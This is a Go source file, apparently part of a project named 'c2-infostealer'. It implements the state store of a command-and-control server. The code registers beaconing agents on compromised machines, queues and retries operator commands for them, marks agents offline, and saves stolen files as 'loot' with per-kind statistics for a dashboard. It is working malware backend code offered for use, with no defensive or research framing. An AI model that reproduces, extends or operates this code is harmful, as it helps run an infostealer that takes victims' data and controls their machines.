package server

import (
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"path/filepath"
	"sort"
	"sync"

	"c2-infostealer/internal/protocol"
)

const maxCommandAttempts = 3

type state struct {
	Agents   map[string]*agentState `json:"agents"`
	Loot     []*protocol.Loot       `json:"loot"`
	Commands []*protocol.CommandLog `json:"commands"`
	NextLoot int64                  `json:"next_loot"`
	NextCmd  int64                  `json:"next_cmd"`
}

type agentState struct {
	protocol.Agent
	Pending []protocol.Command `json:"pending"`
}

// AgentSnapshot is a copy of agent state safe to serialize after the store lock is released.
type AgentSnapshot struct {
	ID        string           `json:"id"`
	Info      protocol.SysInfo `json:"info"`
	FirstSeen int64            `json:"first_seen"`
	LastSeen  int64            `json:"last_seen"`
	Online    bool             `json:"online"`
	Sleep     int              `json:"sleep"`
	Pending   int              `json:"pending"`
	Loot      int              `json:"loot"`
}

// Stats is the dashboard overview payload.
type Stats struct {
	AgentsTotal      int                   `json:"agents_total"`
	AgentsOnline     int                   `json:"agents_online"`
	LootCount        int                   `json:"loot_count"`
	LootBytes        int64                 `json:"loot_bytes"`
	LootByKind       map[string]int        `json:"loot_by_kind"`
	LootByKindBytes  map[string]int64      `json:"loot_by_kind_bytes"`
	CommandsTotal    int                   `json:"commands_total"`
	CommandsByStatus map[string]int        `json:"commands_by_status"`
	RecentLoot       []protocol.Loot       `json:"recent_loot"`
	RecentCommands   []protocol.CommandLog `json:"recent_commands"`
}

type Store struct {
	mu   sync.Mutex
	dir  string
	path string
	st   state
}

func OpenStore(dir string) (*Store, error) {
	s := &Store{dir: dir, path: filepath.Join(dir, "state.json")}
	s.st = state{Agents: map[string]*agentState{}, NextLoot: 1, NextCmd: 1}
	if err := os.MkdirAll(filepath.Join(dir, "loot"), 0o755); err != nil {
		return nil, err
	}
	raw, err := os.ReadFile(s.path)
	if err == nil {
		if err := json.Unmarshal(raw, &s.st); err != nil {
			return nil, err
		}
		if s.st.Agents == nil {
			s.st.Agents = map[string]*agentState{}
		}
		if s.st.NextLoot < 1 {
			s.st.NextLoot = 1
		}
		if s.st.NextCmd < 1 {
			s.st.NextCmd = 1
		}
	} else if !errors.Is(err, os.ErrNotExist) {
		return nil, err
	}
	return s, nil
}

func (s *Store) persistLocked() {
	raw, err := json.MarshalIndent(s.st, "", "  ")
	if err != nil {
		return
	}
	tmp := s.path + ".tmp"
	if os.WriteFile(tmp, raw, 0o600) == nil {
		_ = os.Rename(tmp, s.path)
	}
}

func cloneInfo(i protocol.SysInfo) protocol.SysInfo {
	if i.IPs != nil {
		i.IPs = append([]string(nil), i.IPs...)
	}
	return i
}

func cloneCommandLog(c *protocol.CommandLog) protocol.CommandLog {
	return *c
}

func onlineWindow(a *agentState) int64 {
	interval := a.Info.Interval
	if a.Sleep > interval {
		interval = a.Sleep
	}
	if interval < 1 {
		interval = 10
	}
	w := int64(interval) * 2
	if w < 45 {
		w = 45
	}
	if w > 3600 {
		w = 3600
	}
	return w
}

func (s *Store) snapshotLocked(a *agentState) AgentSnapshot {
	lootCount := 0
	for _, l := range s.st.Loot {
		if l.Agent == a.ID {
			lootCount++
		}
	}
	return AgentSnapshot{
		ID:        a.ID,
		Info:      cloneInfo(a.Info),
		FirstSeen: a.FirstSeen,
		LastSeen:  a.LastSeen,
		Online:    a.Online,
		Sleep:     a.Sleep,
		Pending:   len(a.Pending),
		Loot:      lootCount,
	}
}

func (s *Store) Beacon(req protocol.BeaconRequest, now int64) (AgentSnapshot, []protocol.Command) {
	s.mu.Lock()
	defer s.mu.Unlock()
	a, ok := s.st.Agents[req.ID]
	if !ok {
		a = &agentState{Agent: protocol.Agent{ID: req.ID, FirstSeen: now}}
		s.st.Agents[req.ID] = a
	}
	a.Info = cloneInfo(req.Info)
	a.LastSeen = now
	a.Online = true

	// Commands delivered on a previous beacon but never acknowledged are retried.
	var toSend []protocol.Command
	for _, log := range s.st.Commands {
		if log.Agent != req.ID || log.Status != "delivered" {
			continue
		}
		if log.Attempts >= maxCommandAttempts {
			log.Status = "error"
			log.Output = fmt.Sprintf("no result after %d attempts", maxCommandAttempts)
			log.TS = now
			continue
		}
		toSend = append(toSend, protocol.Command{ID: log.ID, Kind: log.Kind, Args: log.Args})
	}
	toSend = append(toSend, a.Pending...)
	a.Pending = nil
	for _, cmd := range toSend {
		for _, log := range s.st.Commands {
			if log.ID == cmd.ID && log.Agent == req.ID {
				log.Status = "delivered"
				log.Attempts++
				log.DeliveredAt = now
				break
			}
		}
	}
	s.persistLocked()
	return s.snapshotLocked(a), toSend
}

func (s *Store) MarkOffline(now int64) {
	s.mu.Lock()
	defer s.mu.Unlock()
	changed := false
	for _, a := range s.st.Agents {
		if a.Online && now-a.LastSeen > onlineWindow(a) {
			a.Online = false
			changed = true
		}
	}
	if changed {
		s.persistLocked()
	}
}

func (s *Store) Agents() []AgentSnapshot {
	s.mu.Lock()
	defer s.mu.Unlock()
	out := make([]AgentSnapshot, 0, len(s.st.Agents))
	for _, a := range s.st.Agents {
		out = append(out, s.snapshotLocked(a))
	}
	sort.Slice(out, func(i, j int) bool {
		if out[i].LastSeen != out[j].LastSeen {
			return out[i].LastSeen > out[j].LastSeen
		}
		return out[i].ID < out[j].ID
	})
	return out
}

func (s *Store) AgentSnapshot(id string) (AgentSnapshot, bool) {
	s.mu.Lock()
	defer s.mu.Unlock()
	a, ok := s.st.Agents[id]
	if !ok {
		return AgentSnapshot{}, false
	}
	return s.snapshotLocked(a), true
}

func (s *Store) DeleteAgent(id string) bool {
	s.mu.Lock()
	defer s.mu.Unlock()
	if _, ok := s.st.Agents[id]; !ok {
		return false
	}
	delete(s.st.Agents, id)
	kept := make([]*protocol.Loot, 0, len(s.st.Loot))
	for _, l := range s.st.Loot {
		if l.Agent == id {
			_ = os.Remove(filepath.Join(s.dir, "loot", lootName(l.ID)))
			continue
		}
		kept = append(kept, l)
	}
	s.st.Loot = kept
	keptCmds := make([]*protocol.CommandLog, 0, len(s.st.Commands))
	for _, c := range s.st.Commands {
		if c.Agent == id {
			continue
		}
		keptCmds = append(keptCmds, c)
	}
	s.st.Commands = keptCmds
	s.persistLocked()
	return true
}

func (s *Store) Queue(id, kind, args string, now int64) (protocol.Command, bool) {
	s.mu.Lock()
	defer s.mu.Unlock()
	a, ok := s.st.Agents[id]
	if !ok {
		return protocol.Command{}, false
	}
	if kind == "sleep" {
		var secs int
		if _, err := fmt.Sscanf(args, "%d", &secs); err == nil && secs > 0 {
			a.Sleep = secs
		}
	}
	cmd := protocol.Command{ID: s.st.NextCmd, Kind: kind, Args: args}
	s.st.NextCmd++
	a.Pending = append(a.Pending, cmd)
	log := &protocol.CommandLog{ID: cmd.ID, Agent: id, Kind: kind, Args: args, Status: "queued", TS: now}
	s.st.Commands = append(s.st.Commands, log)
	s.persistLocked()
	return cmd, true
}

func (s *Store) Result(res protocol.Result, now int64) {
	s.mu.Lock()
	defer s.mu.Unlock()
	for _, l := range s.st.Commands {
		if l.ID == res.ID && l.Agent == res.Agent {
			l.Status = res.Status
			l.Output = res.Output
			l.ExitCode = res.ExitCode
			l.TS = now
			break
		}
	}
	s.persistLocked()
}

func (s *Store) Commands(agent string) []protocol.CommandLog {
	s.mu.Lock()
	defer s.mu.Unlock()
	out := []protocol.CommandLog{}
	for _, c := range s.st.Commands {
		if c.Agent == agent {
			out = append(out, cloneCommandLog(c))
		}
	}
	return out
}

func (s *Store) AddLoot(meta protocol.LootMeta, data []byte, now int64) (protocol.Loot, error) {
	s.mu.Lock()
	defer s.mu.Unlock()
	if _, ok := s.st.Agents[meta.Agent]; !ok {
		return protocol.Loot{}, errors.New("unknown agent")
	}
	// Reharvests overwrite the same path instead of stacking duplicates.
	for _, existing := range s.st.Loot {
		if existing.Agent == meta.Agent && existing.Path == meta.Path {
			existing.Kind = meta.Kind
			existing.Size = int64(len(data))
			existing.SHA256 = meta.SHA256
			existing.TS = now
			if err := os.WriteFile(filepath.Join(s.dir, "loot", lootName(existing.ID)), data, 0o600); err != nil {
				return protocol.Loot{}, err
			}
			s.persistLocked()
			return *existing, nil
		}
	}
	item := &protocol.Loot{ID: s.st.NextLoot, Agent: meta.Agent, Path: meta.Path, Kind: meta.Kind, Size: int64(len(data)), SHA256: meta.SHA256, TS: now}
	s.st.NextLoot++
	if err := os.WriteFile(filepath.Join(s.dir, "loot", lootName(item.ID)), data, 0o600); err != nil {
		return protocol.Loot{}, err
	}
	s.st.Loot = append(s.st.Loot, item)
	s.persistLocked()
	return *item, nil
}

func (s *Store) Loot(agent string) []protocol.Loot {
	s.mu.Lock()
	defer s.mu.Unlock()
	out := []protocol.Loot{}
	for _, l := range s.st.Loot {
		if agent == "" || l.Agent == agent {
			out = append(out, *l)
		}
	}
	return out
}

func (s *Store) LootByID(id int64) (protocol.Loot, bool) {
	s.mu.Lock()
	defer s.mu.Unlock()
	for _, l := range s.st.Loot {
		if l.ID == id {
			return *l, true
		}
	}
	return protocol.Loot{}, false
}

func (s *Store) Stats(now int64) Stats {
	s.mu.Lock()
	defer s.mu.Unlock()
	st := Stats{
		AgentsTotal:      len(s.st.Agents),
		LootByKind:       map[string]int{},
		LootByKindBytes:  map[string]int64{},
		CommandsByStatus: map[string]int{},
		RecentLoot:       []protocol.Loot{},
		RecentCommands:   []protocol.CommandLog{},
	}
	for _, a := range s.st.Agents {
		if a.Online && now-a.LastSeen <= onlineWindow(a) {
			st.AgentsOnline++
		}
	}
	loot := make([]protocol.Loot, 0, len(s.st.Loot))
	for _, l := range s.st.Loot {
		st.LootCount++
		st.LootBytes += l.Size
		st.LootByKind[l.Kind]++
		st.LootByKindBytes[l.Kind] += l.Size
		loot = append(loot, *l)
	}
	sort.Slice(loot, func(i, j int) bool { return loot[i].TS > loot[j].TS })
	if len(loot) > 10 {
		loot = loot[:10]
	}
	st.RecentLoot = loot

	for _, c := range s.st.Commands {
		st.CommandsTotal++
		st.CommandsByStatus[c.Status]++
	}
	cmds := make([]protocol.CommandLog, 0, len(s.st.Commands))
	for _, c := range s.st.Commands {
		cmds = append(cmds, *c)
	}
	sort.Slice(cmds, func(i, j int) bool {
		if cmds[i].TS != cmds[j].TS {
			return cmds[i].TS > cmds[j].TS
		}
		return cmds[i].ID > cmds[j].ID
	})
	if len(cmds) > 10 {
		cmds = cmds[:10]
	}
	st.RecentCommands = cmds
	return st
}

func lootName(id int64) string {
	return "loot-" + itoa(id)
}

func itoa(n int64) string {
	if n == 0 {
		return "0"
	}
	var b [20]byte
	i := len(b)
	for n > 0 {
		i--
		b[i] = byte('0' + n%10)
		n /= 10
	}
	return string(b[i:])
}
